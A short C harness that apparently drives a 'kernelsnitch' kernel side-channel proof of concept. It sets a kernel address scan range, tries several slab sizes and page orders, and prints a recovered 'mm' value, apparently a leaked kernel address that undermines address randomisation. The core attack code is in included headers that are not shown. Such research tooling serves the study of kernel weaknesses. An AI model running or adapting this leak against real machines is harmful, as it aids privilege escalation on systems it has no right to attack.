#define _GNU_SOURCE
#include <stdio.h>
#include <stdint.h>
#include <unistd.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>
#include <sched.h>
#include <pthread.h>
#include <sys/syscall.h>
#include "kernelsnitch/utils.h"
#include "kernelsnitch/kernelsnitch.h"

unsigned long long ks_scan_lo = 0xffffffe000000000ULL;
unsigned long long ks_scan_hi = 0xfffffff000000000ULL;

int main(int argc, char **argv) {
  size_t szs[]  = {0x380, 0x3c0, 0x400};
  size_t ords[] = {3, 4};
  for (unsigned i = 0; i < sizeof(szs)/sizeof(szs[0]); i++)
    for (unsigned j = 0; j < sizeof(ords)/sizeof(ords[0]); j++) {
      size_t mm = kernelsnitch(szs[i], ords[j]);
      printf("RES sz=%#zx order=%zu => mm=%#zx\n", szs[i], ords[j], mm);
      fflush(stdout);
    }
  return 0;
}
